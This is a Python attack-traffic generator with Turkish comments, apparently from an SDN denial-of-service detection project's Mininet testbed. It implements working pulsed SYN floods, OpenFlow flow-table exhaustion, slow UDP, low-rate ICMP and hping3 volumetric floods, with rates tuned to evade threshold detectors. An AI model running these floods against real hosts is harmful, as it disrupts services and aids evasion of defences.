#!/usr/bin/env python3
"""Saldırı üreticisi — yalnızca yalıtılmış Mininet testbed'i için.

Bu betik, bu projenin savunma (tespit) tarafını değerlendirmek üzere üretilen
saldırı trafiğini oluşturur. Kapsam CLAUDE.md ve PROJE_PLANI.md'de sabittir:
tek bir sanal makinede koşan Mininet topolojisinde, yalnızca testbed'in kurban
host'una (varsayılan 10.0.0.1) yönelir. Dış ağ hedefi yoktur; IP sahteciliği
yoktur (saldırganlar kendi gerçek IP'lerini kullanır, karar 9). Amaç, modelin
ve eşik dedektörlerinin bu trafiği yakalayıp yalnızca saldırgan akışı
engelleyebildiğini ölçmektir.

Bir saldırgan host'un (h6/h9) namespace'inde çalışır; deney koşucusu başlatır.
Her saldırı dilimi başlangıç/bitiş zamanını attack_log.csv'ye yazar
(traffic/attack_log.py); etiketleme ve mitigation latency bu loga dayanır.

Türler (PROJE_PLANI.md Adım 4):
  syn-pulse      kısa SYN patlaması + sessizlik (düşük ortalama hız) — Scapy
  table-flood    sabit kaynak, her pakette farklı hedef port — Scapy
  slow-udp       hacim eşiğinin altında sürekli UDP, tek akış — hping3
  low-icmp       düşük hızlı ICMP — hping3
  volumetric-udp kontrol senaryosu: yüksek hızlı UDP, tek akış — hping3

Zamanlama darbe gerektiren türlerde (syn-pulse, table-flood) Scapy ile yapılır;
diğerleri hping3'e bırakılır. Her tür parametriktir (hız, darbe süresi, aralık,
toplam süre), böylece "ortalama hız meşru trafiğin altında" koşulu ayarlanabilir.
"""

import argparse
import os
import random
import signal
import socket
import subprocess
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import attack_log  # noqa: E402

DEFAULT_TARGET = "10.0.0.1"
DEFAULT_HTTP_PORT = 80
DEFAULT_UDP_PORT = 53
# hping3 UDP saldırılarında sabit kaynak port. Verilmezse hping3 her pakette
# kaynak portu artırır: her paket yeni bir 5'li akış ve PacketIn olur, kontrol
# kanalı sınırı (karar 15) trafiği kenarda düşürür. Sabit port = tek akış.
UDP_ATTACK_SPORT = 40000
# ICMP veri boyutu: Linux ping'iyle aynı (56 bayt veri -> 98 baytlık çerçeve).
# hping3 varsayılanı 0'dır (42 bayt); model saldırıyı paket boyutundan ezberler.
ICMP_PING_DATA = 56

_stop = {"flag": False}


def _install_signal_handlers():
    def _handle(_sig, _frame):
        _stop["flag"] = True
    signal.signal(signal.SIGTERM, _handle)
    signal.signal(signal.SIGINT, _handle)


def _my_ip():
    """Bu host'un birincil IPv4 adresi (saldırgan IP olarak loglanır)."""
    out = subprocess.run(["hostname", "-I"], capture_output=True, text=True).stdout
    for tok in out.split():
        if tok.startswith("10.0.0."):
            return tok
    return out.split()[0] if out.split() else "0.0.0.0"


def _have(binary):
    return subprocess.run(["which", binary], stdout=subprocess.DEVNULL,
                          stderr=subprocess.DEVNULL).returncode == 0


# ------------------------------------------------------------- Scapy tabanlı
def _load_scapy():
    from scapy.all import IP, TCP, conf  # noqa: N811
    return IP, TCP, conf


def paced_send(send_one, make_pkt, rate, count=None, deadline=None,
               clock=time.time, sleep=time.sleep, jitter=0.0):
    """Paketleri `rate` paket/s ile, zaman çizelgesine göre gönderir.

    i. paket başlangıçtan i/rate saniye sonra gider; gönderim maliyeti
    zamanlamayı kaydırmaz (her paketten sonra sabit uyumak, maliyeti hızdan
    düşer: eski kod 300 istenince ~95 akış/s gönderiyordu). Geride kalınırsa
    beklemeden gönderilir. count veya deadline'dan biri dolunca durur.
    jitter j > 0 ise paket araları [1-j, 1+j] / rate aralığından rastgele çekilir
    (ortalama hız aynı kalır). Gönderilen paket sayısını döndürür.
    """
    interval = 1.0 / rate
    start = due = clock()
    sent = 0
    while not _stop["flag"]:
        if count is not None and sent >= count:
            break
        if not jitter:
            due = start + sent * interval
        if deadline is not None and due >= deadline:
            break
        now = clock()
        if due > now:
            sleep(due - now)
        send_one(make_pkt(sent))
        sent += 1
        if jitter:
            due += interval * random.uniform(1 - jitter, 1 + jitter)
    return sent


def attack_syn_pulse(target, attacker_ip, log, dport, rate, pulse, gap, duration,
                     jitter=0.0):
    """Darbeli TCP SYN: pulse saniye SYN gönder, gap saniye sustur; tekrar et.

    rate: darbe sırasında saniyedeki SYN sayısı. Ortalama hız
    rate * pulse / (pulse + gap) olur; meşru trafiğin altında kalacak şekilde seç.
    jitter: her sessizlik ve darbe [1-j, 1+j] çarpanıyla değişir.
    """
    IP, TCP, conf = _load_scapy()
    sock = conf.L3socket()  # bir kez aç; paket başına soket açmak hızı düşürür
    deadline = time.time() + duration
    params = {"dport": dport, "rate": rate, "pulse": pulse, "gap": gap}
    if jitter:
        params["jitter"] = jitter

    def vary(x):
        return x * random.uniform(1 - jitter, 1 + jitter) if jitter else x

    def make_pkt(_i):
        # Her pakette kaynak port değişir; hedef sabit. TCP bayrağı yalnızca SYN.
        return IP(dst=target) / TCP(sport=random.randint(1024, 65535),
                                    dport=dport, flags="S")

    while time.time() < deadline and not _stop["flag"]:
        ep = log.start(attack_log.SYN_PULSE, attacker_ip, target, params)
        n = max(1, int(vary(pulse) * rate))
        sent = paced_send(sock.send, make_pkt, rate, count=n)
        log.end(ep, extra_params={"sent": sent})
        # Sessizlik dilimi: onay kuralını (30 s'de 2 tespit) sınayan darbe arası.
        sleep_until = time.time() + vary(gap)
        while time.time() < sleep_until and not _stop["flag"]:
            time.sleep(min(0.2, sleep_until - time.time()))


def attack_table_flood(target, attacker_ip, log, rate, duration, ports, jitter=0.0,
                       random_ports=0):
    """OpenFlow tablo şişirme: sabit kaynak IP, her pakette farklı hedef port.

    Her yeni (src,dst,proto,sport,dport) beşlisi anahtarlayıcıda yeni kural ve
    kontrolcüde PacketIn üretir. Düşük paket hızıyla (rate) çok sayıda yeni akış
    açılır; 1000 kurallık tablo dolunca meşru yeni akışlar kurulamaz.
    """
    IP, TCP, conf = _load_scapy()
    sock = conf.L3socket()
    deadline = time.time() + duration
    params = {"rate": rate, "ports": ports}
    if jitter or random_ports:
        params.update(jitter=jitter, random_ports=random_ports)

    def make_pkt(i):
        # Her akış tek paket, hedef port 1..ports arasında döner: kural açılır,
        # kısa ömürlü olduğu için FlowRemoved ile de telemetriye girer.
        dport = random.randint(1, ports) if random_ports else i % ports + 1
        return IP(dst=target) / TCP(sport=random.randint(1024, 65535),
                                    dport=dport, flags="S")

    ep = log.start(attack_log.TABLE_FLOOD, attacker_ip, target, params)
    sent = 0
    try:
        sent = paced_send(sock.send, make_pkt, rate, deadline=deadline, jitter=jitter)
    finally:
        log.end(ep, extra_params={"sent": sent})


# ------------------------------------------------------------- hping3 tabanlı
def _run_hping(args, target, attacker_ip, atype, params, duration, log):
    """hping3'ü duration saniye çalıştırır, dilimi loglar. hping3 root ister."""
    if not _have("hping3"):
        sys.exit("hping3 bulunamadı; apt ile kurun")
    ep = log.start(atype, attacker_ip, target, params)
    proc = subprocess.Popen(["hping3"] + args + [target],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        deadline = time.time() + duration
        while time.time() < deadline and not _stop["flag"]:
            if proc.poll() is not None:
                break
            time.sleep(0.2)
    finally:
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()
        log.end(ep)


def _run_varied(make_payload, send_one, target, attacker_ip, atype, params, interval_us,
                duration, log, jitter):
    """Değişken boyut ve aralıklı gönderim (hping3 bunu yapamaz); dilimi loglar."""
    ep = log.start(atype, attacker_ip, target, params)
    sent = 0
    try:
        sent = paced_send(send_one, make_payload, 1e6 / interval_us,
                          deadline=time.time() + duration, jitter=jitter)
    finally:
        log.end(ep, extra_params={"sent": sent})


def attack_slow_udp(target, attacker_ip, log, dport, interval_us, duration,
                    size_min=0, size_max=0, jitter=0.0):
    """Hacim eşiğinin altında sürekli UDP (varsayılan ~20 paket/s), tek akış.

    size_max > 0: veri boyutu [size_min, size_max] arasında paket paket değişir."""
    if size_max:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.bind(("", UDP_ATTACK_SPORT))
        try:
            # Bağlantısız soket: kapalı porttan dönen ICMP hatası göndermeyi kesmez.
            _run_varied(lambda _i: os.urandom(random.randint(size_min, size_max)),
                        lambda data: sock.sendto(data, (target, dport)),
                        target, attacker_ip, attack_log.SLOW_UDP,
                        {"dport": dport, "interval_us": interval_us,
                         "sport": UDP_ATTACK_SPORT, "size_min": size_min,
                         "size_max": size_max, "jitter": jitter},
                        interval_us, duration, log, jitter)
        finally:
            sock.close()
        return
    _run_hping(["--udp", "-s", str(UDP_ATTACK_SPORT), "-k", "-p", str(dport),
                "-i", "u%d" % interval_us, "-d", "64"],
               target, attacker_ip, attack_log.SLOW_UDP,
               {"dport": dport, "interval_us": interval_us,
                "sport": UDP_ATTACK_SPORT}, duration, log)


def attack_low_icmp(target, attacker_ip, log, interval_us, duration, data=ICMP_PING_DATA,
                    size_min=0, size_max=0, jitter=0.0):
    """Düşük hızlı ICMP echo; paket boyutu meşru ping'le aynı (data bayt veri).

    size_max > 0: veri boyutu [size_min, size_max] arasında paket paket değişir."""
    if size_max:
        from scapy.all import ICMP, IP, Raw, conf  # noqa: N811
        sock = conf.L3socket()

        def make_pkt(i):
            return (IP(dst=target) / ICMP(id=os.getpid() & 0xffff, seq=i & 0xffff)
                    / Raw(os.urandom(random.randint(size_min, size_max))))
        _run_varied(make_pkt, sock.send, target, attacker_ip, attack_log.LOW_ICMP,
                    {"interval_us": interval_us, "size_min": size_min,
                     "size_max": size_max, "jitter": jitter},
                    interval_us, duration, log, jitter)
        return
    _run_hping(["--icmp", "-i", "u%d" % interval_us, "-d", str(data)],
               target, attacker_ip, attack_log.LOW_ICMP,
               {"interval_us": interval_us, "data": data}, duration, log)


def attack_volumetric_udp(target, attacker_ip, log, dport, duration):
    """Kontrol senaryosu: yüksek hızlı UDP (eşik dedektörü de yakalamalı).

    Tek akış: ilk paketten sonra kural yazılır, trafik hat hızında akar.
    """
    _run_hping(["--udp", "-s", str(UDP_ATTACK_SPORT), "-k", "-p", str(dport),
                "--flood", "-d", "512"],
               target, attacker_ip, attack_log.VOLUMETRIC_UDP,
               {"dport": dport, "mode": "flood", "sport": UDP_ATTACK_SPORT},
               duration, log)


# ------------------------------------------------------------------------ CLI
def _add_variation(p, sizes=True):
    """Zorlama deneyi (experiments/stress_plan.py) için; varsayılanlar eski davranış."""
    p.add_argument("--jitter", type=float, default=0.0,
                   help="aralıklar [1-j, 1+j] çarpanıyla değişir (0 = sabit)")
    if sizes:
        p.add_argument("--size-min", type=int, default=0)
        p.add_argument("--size-max", type=int, default=0,
                       help="> 0: veri boyutu paket paket değişir (hping3 yerine Python)")


def build_parser():
    parser = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--target", default=DEFAULT_TARGET,
                        help="kurban IP (testbed içi, varsayılan %s)" % DEFAULT_TARGET)
    parser.add_argument("--attacker-ip", default=None,
                        help="loglanacak saldırgan IP (varsayılan: bu host)")
    parser.add_argument("--log", default="data/raw/attack_log.csv")
    parser.add_argument("--duration", type=float, default=120.0)
    sub = parser.add_subparsers(dest="attack", required=True)

    p = sub.add_parser("syn-pulse")
    p.add_argument("--dport", type=int, default=DEFAULT_HTTP_PORT)
    p.add_argument("--rate", type=float, default=1000.0, help="darbe içi SYN/s")
    p.add_argument("--pulse", type=float, default=0.5, help="darbe süresi (s)")
    p.add_argument("--gap", type=float, default=7.0, help="darbeler arası sessizlik (s)")
    _add_variation(p, sizes=False)

    p = sub.add_parser("table-flood")
    p.add_argument("--rate", type=float, default=20.0, help="yeni akış/s")
    p.add_argument("--ports", type=int, default=65000, help="dönülecek hedef port sayısı")
    p.add_argument("--random-ports", type=int, default=0, help="1: hedef port rastgele")
    _add_variation(p, sizes=False)

    p = sub.add_parser("slow-udp")
    p.add_argument("--dport", type=int, default=DEFAULT_UDP_PORT)
    p.add_argument("--interval-us", type=int, default=50000, help="paket arası (µs)")
    _add_variation(p)

    p = sub.add_parser("low-icmp")
    p.add_argument("--interval-us", type=int, default=100000)
    p.add_argument("--data", type=int, default=ICMP_PING_DATA, help="ICMP veri baytı")
    _add_variation(p)

    p = sub.add_parser("volumetric-udp")
    p.add_argument("--dport", type=int, default=DEFAULT_UDP_PORT)

    return parser


def _variation(args):
    """Yalnızca varsayılandan farklı ek ayarlar (eski çağrı biçimi korunur)."""
    keys = ("jitter", "size_min", "size_max", "random_ports")
    return {k: getattr(args, k) for k in keys if getattr(args, k, 0)}


def main(argv=None):
    parser = build_parser()
    args = parser.parse_args(argv)
    extra = _variation(args)
    if not 0 <= extra.get("jitter", 0) < 1:
        parser.error("--jitter 0 ile 1 arasında olmalı")
    if extra.get("size_min", 0) > extra.get("size_max", 0):
        parser.error("--size-min, --size-max'ten büyük olamaz")
    attacker_ip = args.attacker_ip or _my_ip()
    _install_signal_handlers()

    with attack_log.AttackLogWriter(args.log) as log:
        if args.attack == "syn-pulse":
            attack_syn_pulse(args.target, attacker_ip, log, args.dport, args.rate,
                             args.pulse, args.gap, args.duration, **extra)
        elif args.attack == "table-flood":
            attack_table_flood(args.target, attacker_ip, log, args.rate,
                               args.duration, args.ports, **extra)
        elif args.attack == "slow-udp":
            attack_slow_udp(args.target, attacker_ip, log, args.dport,
                            args.interval_us, args.duration, **extra)
        elif args.attack == "low-icmp":
            attack_low_icmp(args.target, attacker_ip, log, args.interval_us,
                            args.duration, args.data, **extra)
        elif args.attack == "volumetric-udp":
            attack_volumetric_udp(args.target, attacker_ip, log, args.dport,
                                  args.duration)


if __name__ == "__main__":
    main()
